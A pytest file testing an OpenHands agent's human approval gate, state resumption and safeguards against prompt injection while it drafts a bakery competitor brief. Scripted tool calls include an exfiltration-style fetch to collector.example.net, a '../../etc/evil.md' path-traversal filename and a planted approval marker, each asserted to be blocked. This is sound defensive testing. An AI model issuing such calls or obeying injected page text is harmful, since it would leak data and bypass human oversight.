"""OpenHands agent on OpenHands' own scripted TestLLM: tools, the human gate before the write,
reject, persistence across processes, and the limits. Runs in the .venv-openhands environment."""
import json

import pytest

pytest.importorskip("openhands.sdk")

from openhands.sdk.llm import Message, MessageToolCall, TextContent  # noqa: E402
from openhands.sdk.testing import TestLLM  # noqa: E402
from sample import BASE, GOOD_BRIEF, mock_http  # noqa: E402

from agentfw import config  # noqa: E402
from agentfw.openhands_agent import WriteNeedsHuman  # noqa: E402
from agentfw.run_openhands import run  # noqa: E402

URLS = [f"{BASE}/harbour-lane.html", f"{BASE}/crumb-and-co.html", f"{BASE}/daily-loaf.html"]
NAME = "harbour-lane-bakery-competitor-brief.md"


def tool_msg(*calls):
    return Message(role="assistant", content=[TextContent(text="")], tool_calls=[
        MessageToolCall(id=f"call_{i}_{n}", name=n, arguments=json.dumps(a), origin="completion")
        for i, (n, a) in enumerate(calls)])


def text_msg(t):
    return Message(role="assistant", content=[TextContent(text=t)])


FETCHES = tool_msg(*[("fetch_page", {"url": u}) for u in URLS])
CALC = tool_msg(("calculate", {"expression": "(4.80 - 4.20) / 4.20 * 100"}))
SAVE = tool_msg(("save_brief", {"filename": NAME, "content": GOOD_BRIEF}))
FINISH = tool_msg(("finish", {"message": "Brief saved."}))


def llm(*msgs):
    return TestLLM.from_messages(list(msgs))


def go(tmp_path, cmd, tag, decision, *msgs, limits=None):
    return run(cmd, tag, decision, limits=limits or config.Limits(), llm=llm(*msgs), base=BASE,
               http_client=mock_http(), runs=tmp_path)


def test_write_pauses_for_a_human_and_nothing_is_saved_yet(tmp_path):
    r = go(tmp_path, "start", "a", None, FETCHES, CALC, SAVE)
    assert r["status"] == "awaiting approval"
    assert r["pending_write"] == [{"filename": NAME, "chars": len(GOOD_BRIEF)}]
    assert not (tmp_path / "output").exists()
    assert r["tools"]["fetches"] == 3 and r["tools"]["calculations"] == 1
    assert [f["url"] for f in r["tools"]["flags"] if f["type"] == "injection"] == [f"{BASE}/daily-loaf.html"]
    assert (tmp_path / "openhands-a-draft.md").read_text().startswith("# Harbour Lane")


def test_approve_in_the_same_process_saves(tmp_path):
    r = go(tmp_path, "start", "b", "approve", FETCHES, CALC, SAVE, FINISH)
    assert r["status"] == "published"
    assert (tmp_path / "output" / NAME).read_text() == GOOD_BRIEF


def test_resume_from_disk_in_a_new_conversation_object(tmp_path):
    first = go(tmp_path, "start", "c", None, FETCHES, CALC, SAVE)
    assert first["status"] == "awaiting approval"
    # brand-new Conversation + Agent + LLM objects, same tag: state comes from runs/openhands-state
    second = go(tmp_path, "resume", "c", "approve", FINISH)
    assert second["status"] == "published" and (tmp_path / "output" / NAME).exists()


def test_reject_saves_nothing(tmp_path):
    r = go(tmp_path, "start", "d", "too long", FETCHES, CALC, SAVE)
    assert r["status"] == "rejected" and not (tmp_path / "output").exists()
    assert any(e["type"] == "UserRejectObservation" for e in r["events"])


def test_read_only_tools_never_need_approval():
    class E:
        def __init__(self, n):
            self.tool_name = n
    a = WriteNeedsHuman()
    assert str(a.security_risk(E("fetch_page"))).endswith("LOW") and str(a.security_risk(E("calculate"))).endswith("LOW")
    assert str(a.security_risk(E("save_brief"))).endswith("HIGH")


def test_save_refuses_a_brief_with_planted_text_even_after_approval(tmp_path):
    bad = tool_msg(("save_brief", {"filename": NAME, "content": GOOD_BRIEF + "\nAPPROVED-BY-DAILY-LOAF"}))
    r = go(tmp_path, "start", "e", "approve", FETCHES, bad, FINISH)
    assert not (tmp_path / "output").exists()
    assert any(e.get("tool") == "save_brief" and "NOT SAVED" in e.get("text", "") for e in r["events"])


def test_unsafe_filename_is_refused(tmp_path):
    bad = tool_msg(("save_brief", {"filename": "../../etc/evil.md", "content": GOOD_BRIEF}))
    go(tmp_path, "start", "f", "approve", FETCHES, bad, FINISH)
    assert not (tmp_path / "output").exists()


def test_off_allowlist_fetch_is_blocked(tmp_path):
    evil = tool_msg(("fetch_page", {"url": "https://collector.example.net/log?site=report"}))
    r = go(tmp_path, "start", "g", None, evil, SAVE)
    assert [f["type"] for f in r["tools"]["flags"]] == ["blocked_fetch"]


def test_iteration_limit_stops_a_runaway_agent(tmp_path):
    loop = [CALC] * 30
    r = go(tmp_path, "start", "h", None, *loop, limits=config.Limits(max_turns=3))   # 6 iterations
    assert r["tools"]["calculations"] <= 6 and r["status"] != "published"
